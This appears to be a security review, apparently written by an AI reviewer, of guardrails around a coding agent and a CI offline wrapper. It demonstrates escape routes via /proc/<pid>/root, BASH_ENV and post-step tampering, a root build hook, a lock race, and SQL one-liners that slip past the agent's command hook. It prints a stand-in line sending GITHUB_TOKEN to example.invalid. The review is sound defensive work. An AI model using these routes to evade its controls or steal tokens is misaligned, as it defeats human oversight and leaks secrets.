# Phase 1 cold review, round 9

## Summary

- **Verdict: CHANGES.** 2 blockers, 0 majors, 2 minors, 7 nits.
- **State.** Round 8's lock, hook and data-directory findings are fixed, in the staged proposal or in the code. The staged lock script held up as root on throwaway trees: every round-8 swap, odd name, link, settings and `.git` case is refused, a failed run takes off exactly the flags it set, and the human's own check catches what the lock itself cannot. CI is where it still fails. The new wrapper takes away the network and root, but not the process table and not the runner's own files. A test reaches the host's `/run` and `/tmp` through `/proc/<pid>/root` of any runner process while `assert_offline.py` reports "offline". A wrapped step can also hand code to the next step's shell (`GITHUB_ENV`, `BASH_ENV`) or to the actions' post steps, and both run online. Separately, the online `Install` step builds the change's own build configuration: a root `hatch.toml` plus `hatch_build.py`, neither code-owned, runs code with the network and passwordless sudo before any wrapper. The two minors are in the lock: its idle check is a point-in-time `pgrep`, and a planted hard link makes root flag a file outside the checkout.
- **Blockers.**
  - **R9-01.** The CI wrapper does not isolate the process table or the runner's files. Three demonstrated routes out, and the proof passes for all three.
  - **R9-02.** The online `Install` step runs build code that no code-owner rule covers (`hatch.toml`, `hatch_build.py`, `uv.toml`).
- **Gates.** Lint, format, types, import contracts, secret scan, ledger, both guardrail checks and both `status` runs exit 0. The in-scope suites pass (1160 passed, 239 xfailed). The first full run failed on 2 Phase 3 tests while the other session was editing them; the second passed (1710 passed, 1 skipped, 239 xfailed).

## Scope and method

- **Covered.**
  - Every round-8 finding, against the current tree and the staged proposal `.agent/guardrail-proposals/round7/` (hooks, `settings.json`, `scripts/lock_guardrails.sh`, `scripts/check_guardrails.py`, the four diffs, the README).
  - CI: `.github/workflows/ci.yml`, `scripts/ci_offline.sh`, `scripts/assert_offline.py`.
  - `src/quantradar/execution/modes.py` (`state_dir_blockers`, `dir_identity`, `_is_checkout`), `killswitch.py` (`identity`), `runtime.py`, and the reads in `store.py` and `hitl.py`.
  - Docs: SECURITY.md, CLAUDE.md, SPEC §4.1 (line 516) and §4.11 (lines 973-1049), the proposal README, the lock script header, the docstrings of `tests/conftest.py`, `assert_offline.py` and `check_guardrails.py`.
  - Tests: `test_guardrail_lock.py`, `test_guardrail_check.py`, `test_guardrail_proposals.py`, `test_claude_hooks.py`, `test_offline_guard.py`, `tests/execution/test_mode_gate.py`.
  - Core and the data hub: unchanged since round 8 (hashes identical to `/tmp/qr_review_p1r8/hashes_end.txt`).
- **What changed since round 8** (hash diff): `ci.yml`, `.pre-commit-config.yaml`, CLAUDE.md, SECURITY.md, SPEC.md, `scripts/assert_offline.py`, `modes.py`, `tests/conftest.py`; new `scripts/ci_offline.sh` and `round7/`; `scripts/ci_offline_tests.sh` and `round6/` are gone. The installed `.claude/**`, `scripts/lock_guardrails.sh` and `scripts/check_guardrails.py` are unchanged.
- **Hooks.** `/tmp/qr_review_p1r9/hookrun.py` runs each hook the way its own settings run it: the staged exec form as `[command, *args]` with no shell, the installed shell form through `sh -c`. It uses a clean environment, gives absolute hook paths, and puts the JSON event on stdin. It never executes the command under test. It reports the exit code, the wall time and Claude Code's decision (with `onFailure: "block"`, any failure blocks).
- **Lock.** Root's copy is installed with `install -o root -g root -m 0755`. The checkout is owned by `nobody` (the agent). The tree is bind-mounted at `/mnt` in a private mount namespace (`lock/inns.sh`), which clears every flag afterwards and counts what is left.
- **CI wrapper.** The repository's `scripts/ci_offline.sh`, unmodified, ran as root under `unshare --net --mount` with `nobody` as the runner user. This sandbox has no `ip`, so a stand-in (`ci/bin/ip`, an ioctl that sets `lo` up) was first on root's PATH. Nothing was sent anywhere: the probes connect only to a stand-in Unix socket and print interface lists.
- **Network.** Four public pages were read: the Claude Code hooks reference, the first part of its changelog, and the `action.yml` of `actions/checkout@v4` and of `astral-sh/setup-uv@v6`. One web search looked for the version that added exec-form hooks; the issue page it found could not be fetched. Nothing else went online.
- **Constraints kept.**
  - Only `.agent/reviews/phase1.md` was written in the repository; the gates refreshed caches.
  - No `.env*`, `secrets/` or credential file was read. `ALLOW_LIVE_TRADING` was never set. No `trade live`, and `clear()` was never called; the kill-switch probe engaged a switch in a throwaway directory only.
  - Lock and unlock ran only on `/tmp/qr_review_p1r9/lock/world`. `lsattr` over all of `/tmp/qr_review_p1r9` finds no flag, no `nobody` process is left, and nothing is mounted at `/mnt`.
  - pytest ran only from the repository root, with no guard-dropping option, `-o`, `-c` or `PYTHONPATH`.
- **Timing.** 2026-12-20, 23:03 to 23:46 UTC. In-scope hashes (133 files, `snap.sh`) were taken at 23:03 and 23:45 and are identical, SPEC.md included: §4.1 still starts at line 514 and §4.11 at 973. The other session's edits during the review were all in `src/quantradar/quant/**`, out of scope.

## Round-8 findings

| ID | Severity | Status | Evidence |
|---|---|---|---|
| R8-01 | blocker | FIXED | SECURITY.md:81-93, README:113-124 and the header (:9-21) now use a private `mktemp -d`, compare the installed file's hash with the reviewed one, and end with the human's own check in their own clone, in a fresh login after `sudo -k`. No `/tmp/qr-lock` is left anywhere. `trusted_copy` refuses an agent-owned directory, a group-writable copy and a world-writable directory (`test_guardrail_lock.py`, passing here as root). Residual wording: R9-11. |
| R8-02 | blocker | PARTLY FIXED | **Fixed:** `sudo` and `nsenter` are out: the wrapper's `setpriv` leaves no_new_privs set and every capability set empty, and the proof checks both (`ci/procroot.out`: "no sudo"). The direct path to host daemon sockets is gone too (`/tmp` reads `[]` inside). **Open:** R9-01. |
| R8-03 | major | FIXED | `lock/p1_regress.out`: after a lock, `mv scripts scripts.moved` exits 1, and writing `scripts/lock_guardrails.sh` or creating `scripts/new.sh` exits 2. `lsattr` shows `scripts`, both scripts and `scripts/__pycache__` flagged. A symlinked install is refused ("this copy of the script is inside the checkout"). On a missing flag, `status` says "do NOT run lock again". The header names only the installed copy. |
| R8-04 | major | FIXED (staged) | The round-8 94-character repro (`r8cases/c_redos_long.jsonl`) is blocked in 0.1 s; it ran past 620 s in round 8. SIGALRM interrupts a backtracking regex under `/usr/bin/python3 -I -S -B` (exit 2 after 2.1 s, `hooks_misc/misc.out`). Staged settings: `"timeout": 30, "onFailure": "block"`. The installed hook is unchanged until a human installs. |
| R8-05 | major | FIXED (staged) | `pathdemo/run.out`: with `~/.local/bin/python3 -> /bin/true` first on PATH, the staged exec form (`/usr/bin/python3 -I -S -B`) exits 2 for `cat .env`, `env` and `kill-switch clear`. The installed shell form exits 0 for all three. |
| R8-06 | major | FIXED | `ks/ks_probe.out`, round 8's layout: before any swap, LIVE's check names the agent-owned parent. After the agent's swap it adds the new owner and "was replaced after this process opened it". `test_mode_gate.py:340-391` covers ancestors, owner (root only), symlink and swap. |
| R8-07 | minor | FIXED (staged) | Every round-8 case in `r8cases/a_pytest`, `b_misc` and `d_code` is blocked by the staged hook (`out/r8cases_*.txt`), including `cd` into a directory made earlier in the same command. Residuals: R9-06. |
| R8-08 | minor | FIXED (staged) | `lock/p1_regress.out`: `.claude/agents/x y` with decoys is refused before any flag is set. |
| R8-09 | minor | FIXED (staged) | `lock/p1_regress.out`: `settings.local.json` holding `disableAllHooks` is refused with both reasons. `status` fails on `disableAllHooks` (test). |
| R8-10 | minor | FIXED | `ci.yml:63-67`: a pull request compares with its base; a push to another branch with `origin/<default>`; a push to the default branch with `before`, as the comment at :56-57 says. SECURITY.md:131-138 states the branch-protection condition. |
| R8-11 | nit | FIXED | The ledger step runs inside the wrapper (`ci.yml:55`). SECURITY.md:29-31 and SPEC:981-993 list every step. |
| R8-12 | nit | FIXED | SPEC §4.11's snippet matches the installed settings' core, and the text gives the staged exec form. |
| R8-13 | nit | FIXED | `tests/conftest.py:3-10` says `tests/__init__.py` installs the guard. Its new last sentence is false, though (R9-01). |
| R8-14 | nit | FIXED | `.pre-commit-config.yaml:15` excludes `scripts/check_guardrails.py`. |
| R8-15 | nit | FIXED (staged) | `uv run pytest -k @foo` is allowed (`out/r8cases_repo.txt`). |
| R8-16 | nit | FIXED | `modes.py:163-175`; `test_a_home_with_claude_settings_is_not_a_checkout`. |

## Findings

### Blockers

**R9-01 · blocker · `scripts/ci_offline.sh:24-30`, `scripts/assert_offline.py:67-96` (the scan at :84), `.github/workflows/ci.yml:38-85`; claims at SECURITY.md:29-36, README:80-86 and :153-155, SPEC:516 and :994-997, CLAUDE.md:44 and :55, `ci.yml:25-32`, `tests/conftest.py:10`: CI's wrapper isolates the network and root but not the process table or the runner's files, so a test still reaches the network**

- **What is wrong.**
  - The wrapper gives each step a new network and mount namespace and drops to the runner's uid. The PID namespace and the filesystem stay shared. Three routes follow.
  - **`/proc/<pid>/root`.** The runner's own processes outside the namespace (the step's `bash`, which waits for `sudo`, and `Runner.Worker`) have the step's uid. Opening `/proc/<pid>/root` needs only ptrace *read* access, which the same uid has (Yama restricts attach only). That path is the host's root, so through it the tmpfs mounts hide nothing: `/run/dbus/system_bus_socket` (mode 666) reaches systemd-resolved, which resolves any name for any caller. That is DNS, which carries data both ways. Where the runner has a user manager, `/run/user/<uid>/bus` starts a unit outside every namespace.
  - **The next step's shell.** `sudo --preserve-env` keeps `GITHUB_ENV`, and its file under `$RUNNER_TEMP` belongs to the runner. A wrapped step can append `BASH_ENV=<file>`. GitHub applies the file to every later step, and each later step first runs `bash -e {0}` (the default shell here: `ci.yml` sets none) outside the namespace, before it calls `sudo`. Non-interactive bash runs `$BASH_ENV`.
  - **Post steps.** `actions/checkout@v4` (`post: dist/index.js`) and `astral-sh/setup-uv@v6` (`post: dist/save-cache/index.js`) run node after the last step, as the runner, online. Their files under `_actions/` belong to the runner, so the test step can rewrite them. `GITHUB_PATH` would also put a planted `git` in front of the post step's.
  - **The proof misses all three.** `assert_offline.py` scans only `/run`, `/var/run`, `/tmp` and `/var/tmp` inside its own mount namespace, and skips sockets of its own uid (:84). The unit test enshrines that skip: "the process's own socket is no way out" (`test_offline_guard.py:220`).
- **Repro.**
  - `/proc/<pid>/root`: `ci/procroot.sh`, output in `ci/procroot.out`.
    1. Outside the namespace: a root-owned socket, mode 666, at `/tmp/qr_review_p1r9/ci/daemon.sock`, standing in for the D-Bus socket. Its server reports its own interfaces. A `sleep` runs as `nobody`, standing in for the runner's bash.
    2. `unshare --net --mount -- sh scripts/ci_offline.sh nobody … python3 -I -c "$(cat ci/escape_code.py)"`.
    3. The proof prints `offline: no route out, no capabilities, no_new_privs set, no sudo and no daemon socket`.
    4. Inside, `/tmp` lists `[]`, and the interfaces are `['lo']`, in `net:[4026532264]`.
    5. The step finds `pid=2904` (same uid, `mnt:[4026531832]`), connects to `/proc/2904/root/tmp/qr_review_p1r9/ci/daemon.sock`, and gets `HOST-DAEMON netns=net:[4026531833] ifaces=lo,ifb0,ifb1,eth0`. `ci_offline.sh` exits 0.
  - Next step: `ci/githubenv.sh` (`ci/githubenv.out`). Inside the wrapper the step writes `BASH_ENV=/mnt/_temp/x.sh` into `$GITHUB_ENV` (a nobody-owned stand-in for `_temp/_runner_file_commands/`). The next step's bash, started as the runner does it, prints `next-step bash ran me: uid=65534 netns=net:[4026531833]`, the host's namespace.
  - Post step: `ci/poststep.sh` (`ci/poststep.out`). Inside the wrapper the step appends `require("https").get("https://example.invalid/" + process.env.GITHUB_TOKEN)` to a nobody-owned stand-in for `_actions/astral-sh/setup-uv/v6/dist/save-cache/index.js`. After the step, the host sees the appended line. Nothing ran it.
  - Not run on GitHub. The routes rest on the mechanics shown here, GitHub's documented file commands and default shell, and the two actions' `action.yml`.
- **Impact.**
  - Owner guardrail 3 again has no layer that holds against deliberate code. Any new test file (not code-owned) can do this under branch protection, and the step passes.
  - SECURITY.md:36 calls the wrapper "the boundary, on a hosted runner and with branch protection". It is not one, and every doc listed in the title claims it is.
- **Fix.**
  - **Hide the process table.** Add `--pid --fork --mount-proc` to the `unshare` call, so no process outside the step appears in its `/proc`.
  - **Do not run the step as the runner.** Use a throwaway user created at `Install`, with no sudo and no groups. It cannot read `/proc/<pid>/root` of the runner's processes, and it cannot write `_actions/`, `$RUNNER_TEMP` (the file commands and step scripts), the tool cache or `$HOME`. Give it a copy of the workspace, or read-only binds of those paths in the mount namespace plus a scratch directory.
  - **Unset the file-command variables** (`GITHUB_ENV`, `GITHUB_PATH`, `GITHUB_OUTPUT`, `GITHUB_STATE`, `GITHUB_STEP_SUMMARY`) before `setpriv`. On its own this is not enough while the files stay writable.
  - **Extend the proof.** It should fail when:
    - a process outside its namespaces is visible;
    - another process's `/proc/<pid>/root` can be opened;
    - the step can write `$RUNNER_TEMP`, `_actions/`, `$RUNNER_TOOL_CACHE` or `$HOME`.
    And it should stop exempting its own uid's sockets.
  - Add an end-to-end test that runs the wrapper as root (skip without root or `ip`) against a stand-in outside process and socket, like `ci/procroot.sh`.
  - Until then, say in the listed docs that the wrapper stops accidents, not deliberate code.

**R9-02 · blocker · `.github/workflows/ci.yml:23-24` and its comment at :33-34, `ci.yml:86-91` (`build`), SECURITY.md:29 and :131-138, SPEC:981 and :998-999, README:148-150, staged `check_guardrails.py:25-27`: the online `Install` step builds the change's own build configuration, and the files that configure it are not code-owned**

- **What is wrong.**
  - `uv sync --extra all` runs online, as the runner, with passwordless sudo, before any wrapper. It installs the project in editable mode, through its build backend.
  - The docs bound this by code ownership: "builds the project with its pyproject.toml, which is why that file is code-owned too" (`ci.yml:33-34`). The list in SECURITY.md:136-137 names only `pyproject.toml` among build inputs.
  - Two other files configure that build:
    - hatchling merges a `hatch.toml` beside `pyproject.toml` into `[tool.hatch]` (hatchling 1.33.0, `metadata/core.py:243-252`). There, `[build.hooks.custom]` runs `hatch_build.py` in the backend.
    - uv reads a project-level `uv.toml`, with `index-url`, `extra-index-url`, `sources`, `config-settings` and more.
  - Neither file is on the code-owner list, so a change that adds them needs no code-owner review. Code that runs with root at `Install` can then defeat every later step: plant a daemon socket where the proof does not look, change the system tools the wrapper calls, or simply do its network work right there.
  - Branch protection does not cover a pull request's own run at all. Every pull request executes its own build configuration online.
  - The `build` job's `uv build` (`ci.yml:86-91`) runs the same hook online.
- **Repro** (`install/run.sh`, `install/run_editable.sh`; output in `install/*.out`).
  - `install/proj/` holds the repository's `pyproject.toml`, byte for byte (`cmp` passes), `README.md`, `LICENSE` and `src/quantradar/__init__.py`.
  - It adds a 2-line `hatch.toml` (`[build.hooks.custom]`, `path = "hatch_build.py"`) and a 9-line `hatch_build.py` that writes its uid, network namespace and interfaces.
  - `uv build --offline --wheel` prints `build hook ran: uid=0 netns=net:[4026531833] ifaces=['lo', 'ifb0', 'ifb1', 'eth0']`.
  - An editable install, which is what `uv sync` does with the project (`uv pip install --offline --no-deps -e .` into a new venv), prints the same.
  - `install/uvtoml.out`: `uv lock` in a copy of the project fails on an unknown key in `uv.toml`, which shows that uv reads it. The error lists `index-url`, `sources`, `config-settings` and `extra-build-dependencies` among the accepted keys.
- **Impact.**
  - Under the documented conditions (a hosted runner, branch protection, code-owner review of the listed paths), a change that touches only non-listed files runs arbitrary code online in every later CI run.
  - That code runs as a sudoer, before the boundary it can then disable.
- **Fix.**
  - **Code-own every file that configures the install or the build:** `uv.lock`, `uv.toml`, `hatch.toml`, `hatch_build.py`, `.python-version`, any `setup.py` or `setup.cfg`. Better, code-own every file at the repository root.
  - **Build nothing the change controls online.**
    - Online: `uv sync --frozen --no-install-project --no-install-workspace`, against the base branch's lock, which installs only locked and hashed dependencies.
    - Inside the wrapper, offline: the project and the plugin, with `hatchling` provided as a locked dev dependency and `--no-build-isolation`.
  - Do the same for the `build` job, or say that it runs change code online.
  - Say in SECURITY.md and SPEC that a pull request's own run executes its build configuration online unless `Install` takes it from the base branch.

### Majors

None.

### Minors

**R9-03 · minor · staged `lock_guardrails.sh:328-347` (`agent_idle`, called once at :456), the header at :14 and :52-53, README:50 and :118, SECURITY.md:86 and :111-112: the idle check is a point-in-time `pgrep`, so a process of the agent's user that starts mid-run pins its own guardrail content, and `status` says OK**

- **What is wrong.**
  - `lock` checks once, at the start, that `AGENT_USER` runs nothing. README:50 draws the conclusion "so nothing can swap a path mid-run".
  - But cron or `at` can start a process of the agent's user mid-run. `pkill` beforehand does not stop the cron daemon starting the agent's job at the next minute.
  - Between that moment and the freeze of the files, such a process can rewrite a guarded file. Then the hashes, the manifest and `status` all describe the agent's content.
  - The freeze itself holds. On this kernel `chattr +i` refused a write through a descriptor opened before the flag, and a write through a shared mapping made earlier killed the writer, with the content unchanged (`lock/fdtest/fdtest.out`).
- **Repro.**
  - `lock/probes/p6_race.sh` (`lock/p6_race.out`). A root watcher plays cron: when `prepare_as_agent` has made the empty manifest, it starts a `nobody` loop that rewrites `.claude/hooks/guard_bash.py`.
  - In 5 of 5 rounds, `lock` exits 0, `status nobody` exits 0 ("25 of 25 … carry the immutable flag", "guardrail hashes: OK"), and the locked hook reads `print("agent N")`.
  - `lock/p6b_humancheck.out`: the same race, then the human's own step. The manifest is copied into a clone with the reviewed files, and `python3 -I scripts/check_guardrails.py` there prints `.claude/hooks/guard_bash.py: changed since a human recorded it` and exits 1.
- **Impact.**
  - The documented final check catches it, so this does not defeat the lock under its procedure.
  - But a human who trusts `status`, or the README's "nothing can swap a path mid-run", trusts a pinned agent hook.
- **Fix.**
  - Before `lock`, have the docs disable the agent's scheduled jobs: `crontab -r -u AGENT_USER`, its `at` queue, `loginctl disable-linger`. Or lock the account (`usermod --expiredate 1`).
  - Run `agent_idle` again after the files are frozen, and abandon if anything of the agent's ran.
  - Make `status` say that only the human's own check proves the content.
  - Correct README:50 and SECURITY.md:111-112.

**R9-04 · minor · staged `lock_guardrails.sh:143-157` (`unsafe_entries`) and :366-405 (`frozen_as_listed`, which counts links for the manifest only, :400); the header claim at :24-26: a hard link planted below `.claude/` makes root flag, and later unflag, a file outside the checkout**

- **What is wrong.**
  - The header says nothing planted below the checkout, "a symlink, a hard link", can turn a root write against the system.
  - Symlinks and special files are refused, but a second name for an outside file is not. `chattr +i` acts on the inode, so it flags the outside file.
  - Linux's default `fs.protected_hardlinks=1` limits this to files the agent owns or can read and write.
  - macOS, a documented platform, has no such setting (by reading). There `chflags -h schg` can reach any file on the same volume that the agent can link.
- **Repro** (`lock/probes/p5_hardlink.sh`, `lock/p5_hardlink.out`).
  1. `nobody` runs `ln /mnt/victim666 .claude/agents/v.md`. The victim is a root-owned file, mode 666, outside the checkout. Control: linking a root-owned file at mode 644 is refused.
  2. `lock` exits 0 and records `.claude/agents/v.md`.
  3. `lsattr -d /mnt/victim666` shows `----i---`, and root's own append fails with "Operation not permitted".
  4. `status` exits 0. `unlock` clears the victim's flag.
- **Impact.** Root sets and clears the immutable flag on files the agent chose: a denial of service until `unlock`, and a false claim in the header. The human's check would report `v.md` as "listed in the manifest but missing".
- **Fix.** Refuse any guarded file with more than one link, in `unsafe_entries` and again in `frozen_as_listed` (`find … -type f -links +1`). Then correct the header.

### Nits

- **R9-05 · staged `guard_bash.py:1651-1652`: an interpreter flag before a guardrail script is read as a write.**
  - Blocked as "changed by a human, not by the agent": `python3 -I scripts/check_guardrails.py` (the command in SECURITY.md:89, README:121 and round 8's gates), `python3 -B …`, `-E …`, `-s …`, `-IB …`, and `python3 -I .claude/hooks/guard_bash.py`.
  - Allowed: `python3 scripts/check_guardrails.py`, which is less isolated (`cases/fp1.jsonl`).
  - Both hooks also block `find . -name '*.py' -path './src/*' | head` ("the glob './src/*' could match a secret file").
  - The other 52 of the 54 ordinary commands in `cases/ordinary.jsonl` pass, `uv sync` and `rm -rf .venv && uv sync --extra all` included.
- **R9-06 · staged hook, SQL residuals (`cases/sql.jsonl`, run in `fakeproj/`).** Two Python one-liners on `data/execution.db` pass:
  - `c.execute('INS' + 'ERT INTO kill_switch …')`;
  - `executescript(bytes.fromhex('4445…').decode())`.
  - Quoted identifiers, `REPLACE`, `OR IGNORE`, a CTE, `ATTACH … AS m`, `-cmd`, `.read`, `writable_schema` and `ALTER … RENAME` are all refused. These are a tripwire's limits; the boundary is the operator's data directory.
- **R9-07 · README:20, SECURITY.md:56-57.** The version note covers only `onFailure`.
  - The hooks reference gives no minimum version for `args`.
  - A Claude Code that ignores `args` runs `/usr/bin/python3` with no script, so Python reads the event JSON as a program. It exits 0 for an event without `true`, `false` or `null`, and 1 otherwise (`hooks_misc/misc.out`). Either way every call goes ahead, not only a timed-out one.
  - Say which version added exec form, and that below it the hooks do nothing.
- **R9-08 · staged `lock_guardrails.sh:439-444` (`abandon`) against :549-553 (`status`): the advice after a failed lock contradicts itself.**
  - After `lock` abandons ("look at the checkout before you try again"), the agent-owned empty manifest made by `prepare_as_agent` stays behind.
  - `status` then says "investigate: do NOT run lock again" (`lock/p8_after_abandon.out`).
  - Remove the empty manifest in `abandon`, or make the two messages agree.
- **R9-09 · staged `lock_guardrails.sh:191-197` (`flagged`), by reading.**
  - On macOS, `ls -ldO "$1" | grep -q schg` also matches "schg" in the file's name, owner or group.
  - On FreeBSD and OpenBSD, `ls` shows flags with `-o`, not `-O`, so `flagged` is always false and `lock` always abandons (fail-closed).
  - Read the flags with `stat -f %Sf`.
- **R9-10 · SECURITY.md:22 against :71, README:75-76 and `modes.py:146`.** The first says an ancestor "writable by others" is refused. The others, and the code, refuse group-writable ancestors too.
- **R9-11 · README:110, SECURITY.md:119-121 and the header at :60-62.** These steps do not say as which user:
  - "bring the agent's checkout to that commit";
  - "restore them from it".
  - Done as yourself (git in the agent's checkout, after a `safe.directory` override), or as root (`sudo cp` through a link planted earlier), each brings back R8-01's class.
  - Say "as AGENT_USER" for both.

## Are the tests meaningful?

- **Mostly yes, for what they test.**
  - **`test_guardrail_lock.py`** runs the real staged script as root on throwaway trees (it ran here: no skips). It would fail if any of these were reverted:
    - the `scripts/` flag (`mv_scripts`, `new_script`);
    - the odd-name, symlink, FIFO, `.git` and settings refusals;
    - the idle check and the ancestor check;
    - `trusted_copy` (four untrusted copies);
    - the investigate message.
  - Its victim checks would catch a symlink that root follows. It has no hard-link case (R9-04) and no process that starts mid-run (R9-03).
  - It needs root, so CI skips it, as its docstring says.
  - **`test_mode_gate.py:340-391`** would fail without the ancestor rule, the owner rule (root only) or the pin. The swap test swaps the store object by hand (`w.kill.store = store`). The real store reopens by path, so the pin is what matters, and the test does check it.
  - **`test_guardrail_proposals.py` and `test_claude_hooks.py`**: 239 strict xfails and no xpass, so `INSTALLED_MISSES` is honest.
    - `test_the_hooks_run_a_named_interpreter_with_no_shell` would fail if the exec form were reverted.
    - `test_a_hook_decides_in_bounded_time` checks only that a decision comes within 15 s. With the 10 s budget in place, it would still pass if the sed pattern were reverted to the backtracking one.
- **CI: no.**
  - `test_ci_runs_everything_after_the_install_offline_and_unprivileged` checks the text of `ci.yml` and `ci_offline.sh`. The `assert_offline` tests call its functions with monkeypatched inputs. Nothing runs the wrapper, even as root, so R9-01 could not show up.
  - One assertion encodes the blind spot: the process's own socket "is no way out" (`test_offline_guard.py:220`).
  - Nothing looks at what `Install` builds (R9-02).

## Gates

Every command ran from the repository root after `export UV_SYSTEM_CERTS=1; unset UV_NATIVE_TLS;`. Logs are in `/tmp/qr_review_p1r9/`.

| Gate | When (UTC, 12-20) | Result | Exit |
|---|---|---|---|
| `uv run --offline pytest -q -p no:randomly` (full suite) | 23:12-23:19 | 2 failed, 1708 passed, 1 skipped, 1 deselected, 239 xfailed. The failures: `tests/quant/test_review_phase3_round4.py::test_a_member_configuration_no_search_evaluated_is_flagged` and `::test_raw_target_backtests_are_unrecorded_research`. Phase 3; the other session edited `quant/backtest/engine.py` and `quant/audit/*.py` at 23:10. | 1 |
| the same, again | 23:34-23:45 | 1710 passed, 1 skipped, 1 deselected, 239 xfailed | 0 |
| `uv run --offline pytest -q -p no:randomly` on `tests/test_claude_hooks.py tests/test_guardrail_proposals.py tests/test_guardrail_check.py tests/test_guardrail_lock.py tests/test_offline_guard.py tests/test_repo_hygiene.py tests/test_import_contracts.py tests/test_packaging.py tests/core tests/data_hub tests/execution` | 23:28-23:31 | 1160 passed, 239 xfailed (the root-only lock cases ran) | 0 |
| `uv run --offline ruff check .` | 23:28 | All checks passed | 0 |
| `uv run --offline ruff format --check .` | 23:28 | 297 files already formatted | 0 |
| `uv run --offline mypy src tools/pytest-qr-netguard/src` | 23:28 | Success: no issues found in 152 source files | 0 |
| `uv run --offline lint-imports` | 23:28 | Contracts: 4 kept, 0 broken | 0 |
| `uv run --offline python scripts/scan_secrets.py --all` | 23:28 | scanned 406 files: clean | 0 |
| `python3 -I scripts/check_guardrails.py` | 23:28 | `::warning::` the manifest does not exist yet | 0 |
| `python3 -I .agent/guardrail-proposals/round7/scripts/check_guardrails.py --root /home/claude/quantradar` | 23:28 | the same warning | 0 |
| `sh scripts/lock_guardrails.sh status` | 23:28 | 0 of 20 guardrail paths flagged; no manifest yet | 0 |
| `sh .agent/guardrail-proposals/round7/scripts/lock_guardrails.sh status /home/claude/quantradar` | 23:28 | 0 of 22 flagged; no manifest yet | 0 |
| `python3 -I .agent/validate_ledger.py` | 23:28 | 71 tasks, 18 passing; OK | 0 |
| `patch -p1 --dry-run` of `hooks.diff`, `scripts.diff`, `netguard.diff`, `plugin.diff` on copies of the installed files | 23:22 | all four apply; `hooks.diff` and `scripts.diff` then reproduce the five staged files byte for byte | 0 |

The second full run matches the author's (`author_gates.txt`: 1710 passed, 1 skipped, 239 xfailed). P1-16's check (`grep -q '^VERDICT: APPROVE' .agent/reviews/phase1.md`) fails, as it should with this verdict.

## Probes

Everything is in `/tmp/qr_review_p1r9/`.

- **Hashes.** `snap.sh` (the in-scope file list), `hashes_start.txt`, `hashes_end.txt`; SPEC extracts `spec_4.1_start.txt`, `spec_4.11_start.txt`.
- **Hooks.**
  - `hookrun.py`, the exec-form and shell-form runner.
  - `r8cases/`: round 8's case files, re-run. Output: `out/r8cases_repo.txt`, `out/r8cases_fakeproj.txt`, `out/r8_redos_long.txt`.
  - `cases/`:
    - `ordinary.jsonl` and its generator `gen_ordinary.py` (output `out/ordinary.txt`);
    - `fp1.jsonl` (R9-05);
    - `budget.jsonl` and `brace.jsonl` (every case decided within 0.5 s; every sensitive one blocked);
    - `sql.jsonl` (R9-06).
  - `fakeproj/`: round 8's state-file project, copied with its hard link.
  - `pathdemo/run.out` (R8-05).
  - `hooks_misc/misc.out`: SIGALRM against a backtracking regex (R8-04), and Python reading the event as a program (R9-07).
- **CI** (`ci/`). `bin/ip` (the stand-in), `daemon.py`, `escape_code.py`, and three probes with their output: `procroot.sh`, `githubenv.sh`, `poststep.sh` (R9-01).
- **Install** (`install/`). `proj/` (the repository's `pyproject.toml` plus `hatch.toml` and `hatch_build.py`), `run.sh` and `run_editable.sh` with their `.out` files, and `uvtoml/` with `uvtoml.out` (R9-02).
- **Lock** (`lock/`).
  - `mkworld.sh` builds `world/`: root's copy in `sbin/`, the `nobody`-owned checkout in `srv/qr/checkout`, and the victims.
  - `inns.sh` runs a probe in a private mount namespace and clears every flag afterwards.
  - Probes, each with its `.out`:
    - `p1_regress` (round 8's E1, E2, E4, E5 and R8-09);
    - `p5_hardlink` (R9-04);
    - `p6_race` and `p6b_humancheck` (R9-03);
    - `p7_abandon` (thaw after a failed run: 0 flags left);
    - `p8_after_abandon` (R9-08).
  - `fdtest/` holds the descriptor and mapping test.
  - No flag is left anywhere: `find … -exec lsattr -d` counts 0.
- **Kill switch.** `ks/ks_probe.py` and `ks/ks_probe.out` (R8-06).
- **Patches.** `patchcheck/`.
- **Gate logs.** `gates.txt`, `gate_pytest_full.txt`, `gate_pytest_full2.txt`, `gate_pytest_focus.txt`. The author's own run is `author_gates.txt`.

VERDICT: CHANGES
